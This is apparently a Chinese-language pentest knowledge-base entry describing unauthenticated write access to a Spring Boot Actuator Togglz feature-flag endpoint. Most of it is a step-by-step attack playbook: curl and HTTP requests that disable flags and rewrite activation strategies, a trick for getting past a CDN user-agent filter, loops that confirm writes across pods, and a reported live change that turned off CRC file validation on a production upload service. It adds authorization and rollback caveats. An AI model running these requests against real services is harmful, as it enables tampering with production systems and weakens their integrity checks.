# Spring Boot Actuator /actuator/togglz/{feature} 未授权直写（Togglz 特性开关）

> 同入口只读结论见 kb id=1663；控制台 `/togglz/edit` + 实例内 CSRF 的写面见 kb id=1687。
> 本条是第三条独立路径：**Actuator 写端点，无 CSRF、可写 strategy**。

## 结论

Spring Boot 应用把 Togglz 的 Actuator 端点整块暴露在公网，且写端点 `POST /<PREFIX>/actuator/togglz/{feature}` 无任何鉴权、无 CSRF：

- `GET  /<PREFIX>/actuator/togglz` 匿名 200，返回全部开关的 `name/enabled/strategy/params`，可作为写后对照；
- `POST /<PREFIX>/actuator/togglz/{feature}` 匿名 200，body `{"enabled":bool,"strategy":"<id>"}` 直接改写运行时开关；
- 与 `/togglz/edit` 的区别：不需要先 GET 页面取 `togglz_csrf`，不受 token 的 10 分钟 TTL 与实例绑定限制；并且**能改写激活策略 strategy**，不只是 enabled；
- `params` 不能经此端点写：带 `params` 会回 400 `{"errorCode":9003,"title":"MISSING_REQUEST_PARAMETER"}`。

实测影响：在生产文件上传服务上匿名把 `VALIDATE_CRC`（文件 CRC 完整性校验）`true → false`，并把其策略从无改为 `username`，全部改动后已恢复（10/10 回读 `enabled=true, strategy=null`）。

## 前置条件

1. Spring Boot + Togglz，端点挂在 `/<PREFIX>/actuator/togglz`（`<PREFIX>` 可能是服务名，如 `/ft-filenet-upload`）。
2. 前置 Akamai/CDN：**必须带移动端 UA** `okhttp/4.12.0`，浏览器/裸 curl UA 常被 UA ACL 403。
3. 本机挂代理时 `--noproxy '*'`（Python `s.trust_env = False`），否则代理页会造出假 200。
4. 零 Cookie、零 Authorization、零账号。
5. 已授权 + 已记录基线 + 已准备逐实例回滚（这是生产控制面写操作）。

## 1) 基线（判据：200 + JSON 数组，元素含 enabled/strategy/params）

```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -H 'Accept: application/json' \
  https://<HOST>/<PREFIX>/actuator/togglz
```

```json
[{"name":"ATIVAR_VALIDATE_CRC","enabled":true,"strategy":null,"params":{}},
 {"name":"VALIDATE_CRC","enabled":true,"strategy":null,"params":{}}]
```

多实例时先连发若干次，确认各实例初始值一致，否则后续差分会被污染。

## 2) 写 enabled（关闭开关）

```http
POST /<PREFIX>/actuator/togglz/VALIDATE_CRC HTTP/1.1
Host: <HOST>
User-Agent: okhttp/4.12.0
Content-Type: application/json

{"enabled":false}
```

```http
HTTP/1.1 200
{"metadata":{"label":"New functionality to validate the file's crc code", "...":"..."},
 "name":"VALIDATE_CRC","enabled":false,"strategy":null,"params":{}}
```

**判据：200 且响应体回显 `"enabled":false`。** 响应体就是该实例写后状态，可直接当第一层证据，随后必须用 GET 回读做独立对照。

curl 版：

```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -X POST \
  -H 'Content-Type: application/json' \
  -d '{"enabled":false}' \
  https://<HOST>/<PREFIX>/actuator/togglz/<TOGGLE>
```

## 3) 写 strategy（改激活策略，比 enabled 更强的证据）

```http
POST /<PREFIX>/actuator/togglz/VALIDATE_CRC HTTP/1.1
Host: <HOST>
User-Agent: okhttp/4.12.0
Content-Type: application/json

{"enabled":true,"strategy":"username"}
```

```
HTTP/1.1 200
{"name":"VALIDATE_CRC","enabled":true,"strategy":"username","params":{}}
```

`strategy` 取值是 Togglz 内置策略名（`username`、`gradual-rollout`、`release-date` 等），会改变功能激活范围；写 `username` 意味着只对特定用户名启用，属生产语义级改动。

## 4) 边界：params 不可写（别误判为「端点只读」）

```http
POST /<PREFIX>/actuator/togglz/VALIDATE_CRC
Content-Type: application/json

{"enabled":true,"params":{"users":"SPIBE02"}}
```

```
HTTP/1.1 400
{"errorCode":9003,"title":"MISSING_REQUEST_PARAMETER"}
```

结论：该端点只接受 `enabled` 与 `strategy`；策略参数（如用户白名单）需走控制台表单 `p1..p16`。

## 5) 回读差分（多实例必做）

开关状态默认是**进程内存态**（无 StateRepository 时），写只落在命中的那个 pod：

```bash
for i in $(seq 1 10); do
  curl -s --noproxy '*' -A 'okhttp/4.12.0' -H 'Accept: application/json' \
    https://<HOST>/<PREFIX>/actuator/togglz \
  | grep -o '"name":"<TOGGLE>","enabled":[a-z]*,"strategy":[^,]*'
  sleep 0.3
done
```

判据：任一次出现目标值即写成功；**全部旧值不代表失败**，只代表没命中被写实例。

## 6) 回滚（必做，逐实例）

```bash
for i in $(seq 1 10); do
  curl -s -o /dev/null --noproxy '*' -A 'okhttp/4.12.0' -X POST \
    -H 'Content-Type: application/json' -d '{"enabled":true}' \
    https://<HOST>/<PREFIX>/actuator/togglz/<TOGGLE>
done
```

若 strategy 被改过，需回空：先 `GET /<PREFIX>/togglz/index` 取本实例 `togglz_csrf`，再

```http
POST /<PREFIX>/togglz/edit
Content-Type: application/x-www-form-urlencoded

togglz_csrf=<token>&f=<TOGGLE>&enabled=enabled&strategy=&p1=&p2=...&p16=
```

成功判据：302 到 `.../togglz/index`；**401 `Invalid CSRF Token` = token 不是本实例/已过期**，重新取 token 重试。最后 10 次 GET 回读须全部 `enabled` 原值、`strategy:null`。

## 与既有三条路径的差异

| 路径 | 需要 CSRF token | 可写 strategy | 证据形态 |
|---|---|---|---|
| `GET /actuator/togglz`（id=1663） | — | 只读 | 200 + JSON |
| `POST /togglz/edit`（id=1687） | 是（实例内 ~10min TTL） | 是（表单 p1..p16） | 302 + 回读差分 |
| **`POST /actuator/togglz/{feature}`（本条）** | **否** | **是（JSON）** | **200 回显 + 回读差分** |

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 403 + Akamai/边缘错误页 | UA ACL，换 `okhttp/4.12.0` |
| 404 | `<PREFIX>` 猜错；从前端 bundle、其它 actuator 端点或错误回显找真实 context-path |
| 200 但 body 无 `name` 字段 | SPA 回退页/代理伪页；本机有代理必须 `--noproxy '*'` |
| 400 `MISSING_REQUEST_PARAMETER` | 试图写 `params`；改只写 `enabled`/`strategy` |
| 写入 200 但回读始终旧值 | 多实例内存态：增加回读次数、重试写以命中所有 pod；或观察 `/togglz/index` 按钮状态 |
| 405 / 415 | 方法或 Content-Type 不对；必须 POST + `application/json` |
| 改了又自己变回去 | 实例重启或另有 pod 未写；内存态特性，本身就是「写确实落到运行时」的旁证 |

## 注意

- 这是**生产写面**：关闭 CRC/校验类开关会直接影响真实文件上传业务，改策略会改变功能可见范围。只在明确授权下做，改动最小化并立刻回滚。
- 写后证据必须包含「基线 + 写响应体 + 独立 GET 回读 + 回滚后回读」四段，缺一段不足以定性。
- 条目内容已脱敏，不含账号口令。